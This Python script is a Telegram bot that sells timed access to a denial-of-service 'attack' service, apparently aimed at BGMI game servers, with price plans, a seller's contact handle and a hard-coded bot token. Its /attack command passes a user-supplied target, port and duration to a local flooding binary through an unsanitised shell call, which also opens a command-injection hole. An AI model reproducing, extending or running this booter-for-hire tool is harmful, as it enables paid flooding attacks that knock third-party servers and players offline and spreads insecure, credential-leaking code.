#!/usr/bin/python3

import telebot
import subprocess
import requests
import datetime
import os
import threading
import time

# Insert your Telegram bot token here
BOT_TOKEN = '8734490926:AAFCEcDS6lAFzmJ1dwSsp3c_gs8RpIqOWUg'
bot = telebot.TeleBot(BOT_TOKEN)

# Admin user IDs
ADMIN_IDS = ["6097547199"]

# File paths
USER_FILE = "users.txt"
FREE_USER_FILE = "free_users.txt"
LOG_FILE = "log.txt"

# Global variables
allowed_user_ids = []
free_user_credits = {}
user_approval_expiry = {}
bgmi_cooldown = {}
COOLDOWN_TIME = 30  # seconds

def read_users():
    """Read user IDs from the users file"""
    global allowed_user_ids
    try:
        with open(USER_FILE, "r") as file:
            allowed_user_ids = [line.strip() for line in file.read().splitlines() if line.strip()]
        return allowed_user_ids
    except FileNotFoundError:
        allowed_user_ids = []
        return []

def read_free_users():
    """Read free users and their credits from the file"""
    global free_user_credits
    free_user_credits = {}
    try:
        with open(FREE_USER_FILE, "r") as file:
            lines = file.read().splitlines()
            for line in lines:
                if line.strip():
                    user_info = line.split()
                    if len(user_info) == 2:
                        user_id, credits = user_info
                        free_user_credits[user_id] = int(credits)
    except FileNotFoundError:
        pass

def log_command(user_id, target, port, time_duration):
    """Log command to the log file"""
    try:
        user_info = bot.get_chat(int(user_id))
        username = f"@{user_info.username}" if user_info.username else f"UserID: {user_id}"
        
        with open(LOG_FILE, "a", encoding='utf-8') as file:
            file.write(f"Username: {username}\n")
            file.write(f"Target: {target}\n")
            file.write(f"Port: {port}\n")
            file.write(f"Time: {time_duration}\n")
            file.write(f"Timestamp: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
    except Exception as e:
        print(f"Error logging command: {e}")

def record_command_logs(user_id, command, target=None, port=None, time_duration=None):
    """Record command logs in simple format"""
    log_entry = f"UserID: {user_id} | Time: {datetime.datetime.now()} | Command: {command}"
    if target:
        log_entry += f" | Target: {target}"
    if port:
        log_entry += f" | Port: {port}"
    if time_duration:
        log_entry += f" | Time: {time_duration}"
    
    try:
        with open(LOG_FILE, "a", encoding='utf-8') as file:
            file.write(log_entry + "\n")
    except Exception as e:
        print(f"Error recording command log: {e}")

def clear_logs():
    """Clear the logs file"""
    try:
        with open(LOG_FILE, "w") as file:
            pass
        return "Logs cleared successfully ✅"
    except Exception:
        return "Failed to clear logs ❌"

def get_remaining_approval_time(user_id):
    """Calculate remaining approval time"""
    expiry_date = user_approval_expiry.get(user_id)
    if expiry_date:
        remaining_time = expiry_date - datetime.datetime.now()
        if remaining_time.total_seconds() < 0:
            return "Expired"
        return str(remaining_time).split('.')[0]  # Remove microseconds
    return "N/A"

def set_approval_expiry_date(user_id, duration, time_unit):
    """Set approval expiry date"""
    current_time = datetime.datetime.now()
    if time_unit in ["hour", "hours"]:
        expiry_date = current_time + datetime.timedelta(hours=duration)
    elif time_unit in ["day", "days"]:
        expiry_date = current_time + datetime.timedelta(days=duration)
    elif time_unit in ["week", "weeks"]:
        expiry_date = current_time + datetime.timedelta(weeks=duration)
    elif time_unit in ["month", "months"]:
        expiry_date = current_time + datetime.timedelta(days=30 * duration)
    else:
        return False
    
    user_approval_expiry[user_id] = expiry_date
    return True

def is_authorized(user_id):
    """Check if user is authorized (admin or approved user with valid expiry)"""
    if str(user_id) in ADMIN_IDS:
        return True
    
    if str(user_id) not in allowed_user_ids:
        return False
    
    # Check expiry
    remaining = get_remaining_approval_time(str(user_id))
    return remaining != "Expired" and remaining != "N/A"

def start_attack_reply(message, target, port, time_duration):
    """Send attack started reply"""
    user_info = message.from_user
    username = f"@{user_info.username}" if user_info.username else user_info.first_name
    
    response = f"{username}, 𝐀𝐓𝐓𝐀𝐂𝐊 𝐒𝐓𝐀𝐑𝐓𝐄𝐃.🚀🚀\n\n𝐓𝐚𝐫𝐠𝐞𝐭: {target}\n𝐏𝐨𝐫𝐭: {port}\n𝐓𝐢𝐦𝐞: {time_duration} 𝐒𝐞𝐜𝐨𝐧𝐝𝐬\n𝐌𝐞𝐭𝐡𝐨𝐝: VIP- @kingthenos_bhai KA KALA JADU"
    bot.reply_to(message, response)

# Initialize data on startup
read_users()
read_free_users()

# Admin Commands
@bot.message_handler(commands=['add'])
def add_user(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    command = message.text.split()
    if len(command) < 3:
        bot.reply_to(message, "Usage: /add <user_id> <duration> (e.g., /add 123456 1day)")
        return

    user_to_add = command[1]
    duration_str = command[2]

    try:
        # Parse duration (e.g., "1day", "2hours")
        duration = int(duration_str[:-4]) if len(duration_str) > 4 else int(duration_str)
        time_unit = duration_str[-4:].lower() if len(duration_str) > 4 else "hours"
        
        if set_approval_expiry_date(user_to_add, duration, time_unit):
            if user_to_add not in allowed_user_ids:
                allowed_user_ids.append(user_to_add)
                with open(USER_FILE, "a") as file:
                    file.write(f"{user_to_add}\n")
            response = f"✅ User {user_to_add} added for {duration} {time_unit}. Expires: {user_approval_expiry[user_to_add].strftime('%Y-%m-%d %H:%M:%S')}"
        else:
            response = "❌ Failed to set expiry date"
    except (ValueError, IndexError):
        response = "❌ Invalid format. Use: 1hour, 2days, 3weeks, 4months"

    bot.reply_to(message, response)

@bot.message_handler(commands=['remove'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    command = message.text.split()
    if len(command) < 2:
        bot.reply_to(message, "Usage: /remove <user_id>")
        return

    user_to_remove = command[1]
    if user_to_remove in allowed_user_ids:
        allowed_user_ids.remove(user_to_remove)
        user_approval_expiry.pop(user_to_remove, None)
        with open(USER_FILE, "w") as file:
            for uid in allowed_user_ids:
                file.write(f"{uid}\n")
        bot.reply_to(message, f"✅ User {user_to_remove} removed")
    else:
        bot.reply_to(message, f"❌ User {user_to_remove} not found")

@bot.message_handler(commands=['clearlogs'])
def clear_logs_cmd(message):
    user_id = str(message.chat.id)
    if user_id in ADMIN_IDS:
        bot.reply_to(message, clear_logs())
    else:
        bot.reply_to(message, "Only admins can use this command!")

@bot.message_handler(commands=['clearusers'])
def clear_users_cmd(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    global allowed_user_ids, user_approval_expiry
    allowed_user_ids = []
    user_approval_expiry = {}
    try:
        with open(USER_FILE, "w") as file:
            pass
        bot.reply_to(message, "✅ All users cleared")
    except Exception:
        bot.reply_to(message, "❌ Failed to clear users")

@bot.message_handler(commands=['allusers'])
def show_all_users(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    if not allowed_user_ids:
        bot.reply_to(message, "❌ No authorized users")
        return

    response = "👥 Authorized Users:\n\n"
    for uid in allowed_user_ids:
        try:
            expiry = user_approval_expiry.get(uid, 'Permanent')
            remaining = get_remaining_approval_time(uid)
            response += f"• ID: `{uid}` | Expires: {expiry} | Remaining: {remaining}\n"
        except:
            response += f"• ID: `{uid}`\n"
    
    bot.reply_to(message, response, parse_mode='Markdown')

@bot.message_handler(commands=['logs'])
def show_logs(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    if os.path.exists(LOG_FILE) and os.path.getsize(LOG_FILE) > 0:
        try:
            with open(LOG_FILE, "rb") as file:
                bot.send_document(message.chat.id, file, caption="📋 Command Logs")
        except Exception as e:
            bot.reply_to(message, f"❌ Error sending logs: {e}")
    else:
        bot.reply_to(message, "❌ No logs found")

@bot.message_handler(commands=['broadcast'])
def broadcast_message(message):
    user_id = str(message.chat.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "Only admins can use this command!")
        return

    command = message.text.split(maxsplit=1)
    if len(command) < 2:
        bot.reply_to(message, "Usage: /broadcast <message>")
        return

    success_count = 0
    with open(USER_FILE, "r") as file:
        user_ids = file.read().splitlines()
    
    for uid in user_ids:
        try:
            bot.send_message(uid, f"📢 Admin Broadcast:\n\n{command[1]}")
            success_count += 1
            time.sleep(0.05)  # Rate limit
        except:
            continue
    
    bot.reply_to(message, f"✅ Broadcast sent to {success_count} users")

# User Commands
@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    if not is_authorized(user_id):
        bot.reply_to(message, "🚫 Unauthorized! Contact @kingthenos_bhai to buy access")
        return

    # Cooldown check (admins bypass)
    if user_id not in ADMIN_IDS:
        now = datetime.datetime.now()
        if user_id in bgmi_cooldown:
            elapsed = (now - bgmi_cooldown[user_id]).total_seconds()
            if elapsed < COOLDOWN_TIME:
                remaining = int(COOLDOWN_TIME - elapsed)
                bot.reply_to(message, f"⏳ Cooldown! Wait {remaining}s")
                return
        bgmi_cooldown[user_id] = now

    command = message.text.split()
    if len(command) != 4:
        bot.reply_to(message, "✅ Usage: /attack <target> <port> <time>")
        return

    try:
        target = command[1]
        port = int(command[2])
        duration = int(command[3])
        
        if duration > 1000:
            bot.reply_to(message, "❌ Max duration: 1000s")
            return

        # Log and start attack
        record_command_logs(user_id, '/attack', target, port, duration)
        log_command(user_id, target, port, duration)
        start_attack_reply(message, target, port, duration)

        # Run attack in background thread
        def run_attack():
            try:
                subprocess.run(f"./king {target} {port} {duration} 100", shell=True, timeout=duration+10)
                bot.reply_to(message, f"✅ Attack finished: {target}:{port} ({duration}s)")
            except subprocess.TimeoutExpired:
                bot.reply_to(message, "⚠️ Attack timeout")
            except Exception as e:
                bot.reply_to(message, f"❌ Attack error: {e}")

        threading.Thread(target=run_attack, daemon=True).start()

    except ValueError:
        bot.reply_to(message, "❌ Invalid port or duration")

@bot.message_handler(commands=['myinfo'])
def get_user_info(message):
    user_id = str(message.chat.id)
    user_info = message.from_user
    username = f"@{user_info.username}" if user_info.username else user_info.first_name
    role = "👑 Admin" if user_id in ADMIN_IDS else "👤 User"
    expiry = user_approval_expiry.get(user_id, 'N/A')
    remaining = get_remaining_approval_time(user_id)
    
    response = f"""👤 Your Info:
🆔 ID: `{user_id}`
📝 Username: {username}
🔖 Role: {role}
📅 Expires: {expiry}
⏳ Remaining: {remaining}"""
    
    bot.reply_to(message, response, parse_mode='Markdown')

@bot.message_handler(commands=['mylogs'])
def show_my_logs(message):
    user_id = str(message.chat.id)
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Not authorized")
        return

    try:
        if not os.path.exists(LOG_FILE):
            bot.reply_to(message, "❌ No logs found")
            return

        with open(LOG_FILE, "r", encoding='utf-8') as file:
            lines = file.readlines()
            user_logs = [line for line in lines if f"UserID: {user_id}" in line]
        
        if user_logs:
            log_text = "📋 Your Logs:\n" + "".join(user_logs[-20:])  # Last 20 logs
            if len(log_text) > 4096:
                log_text = log_text[:4090] + "\n... (truncated)"
            bot.reply_to(message, log_text)
        else:
            bot.reply_to(message, "❌ No logs found for you")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {e}")

# General Commands
@bot.message_handler(commands=['start', 'help'])
def show_help(message):
    help_text = """🤖 Available Commands:

💥 /attack <target> <port> <time> - Start attack
💥 /myinfo - Your account info
💥 /mylogs - Your attack logs
💥 /rules - Bot rules
💥 /plan - Pricing plans

Admin only:
💥 /admincmd - Admin commands list

👑 Buy access: @kingthenos_bhai
📢 Channel: https://t.me/+Bz7yCgbYk7RkNzQ9"""
    bot.reply_to(message, help_text)

@bot.message_handler(commands=['rules'])
def show_rules(message):
    rules = """⚠️ Bot Rules:

1️⃣ Don't spam attacks (risk of ban)
2️⃣ No concurrent attacks
3️⃣ Join channel: https://t.me/+Bz7yCgbYk7RkNzQ9
4️⃣ Follow cooldowns"""
    bot.reply_to(message, rules)

@bot.message_handler(commands=['plan'])
def show_plans(message):
    plans = """💎 VIP Plan:

⏱️ Attack Time: 300s
⚡ Cooldown: 10s
🔄 Concurrent: 5

💰 Prices:
3 days → 200 Rs
1 week → 300 Rs
1 month → 500 Rs

Contact: @kingthenos_bhai"""
    bot.reply_to(message, plans)

@bot.message_handler(commands=['admincmd'])
def show_admin_cmds(message):
    admin_cmds = """🔧 Admin Commands:

👥 /add <id> <time> - Add user
🗑️ /remove <id> - Remove user
📋 /allusers - List users
📂 /logs - Download logs
📢 /broadcast <msg> - Broadcast
🧹 /clearlogs - Clear logs
🧹 /clearusers - Clear users"""
    bot.reply_to(message, admin_cmds)

# Handle non-command messages
@bot.message_handler(func=lambda message: True)
def handle_unknown(message):
    bot.reply_to(message, "Use /help to see available commands!")

if __name__ == "__main__":
    print("Bot started...")
    # Handle polling errors
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as e:
            print(f"Polling error: {e}")
            time.sleep(15)